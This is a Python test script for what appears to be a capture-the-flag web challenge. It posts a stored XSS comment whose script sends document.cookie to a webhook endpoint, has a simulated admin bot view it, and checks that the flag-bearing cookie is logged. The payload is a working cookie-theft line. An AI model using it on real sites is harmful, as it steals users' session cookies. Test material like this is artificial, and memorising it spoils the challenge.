import sys
import os
import time

TEST_FLAG = "CTF{test_xss_dynamic_112233}"
os.environ["FLAG"] = TEST_FLAG
sys.path.insert(0, os.path.dirname(__file__))

import app

app.init_db()
client = app.app.test_client()

r_comms = client.get('/api/comments').get_json()
assert len(r_comms) >= 3, f"Expected at least 3 initial comments, got {len(r_comms)}"

client.post('/api/webhook/clear')

payload_xss = "<script>fetch('/api/webhook?cookie=' + document.cookie)</script>"
r_post = client.post('/api/comments', json={
    'author': 'Hacker Student',
    'content': payload_xss
}).get_json()

assert r_post.get('success') is True, f"Comment submission failed: {r_post}"
comment_id = r_post.get('id')

app.bot_visit_comment(comment_id)

time.sleep(0.3)
logs = client.get('/api/webhook/logs').get_json()
assert len(logs) > 0, "Webhook logs should contain at least 1 exfiltrated request"

found_flag = False
for log in logs:
    query = log.get('query_params', '')
    if 'ADMIN_TOKEN' in query and TEST_FLAG in query:
        found_flag = True
        print(f"SUCCESS: Cookie exfiltrated successfully into webhook log: {query}")
        break

assert found_flag, f"Dynamic flag was not found in webhook logs: {logs}"
print("SUCCESS: XSS Stored unit test verified perfectly!")
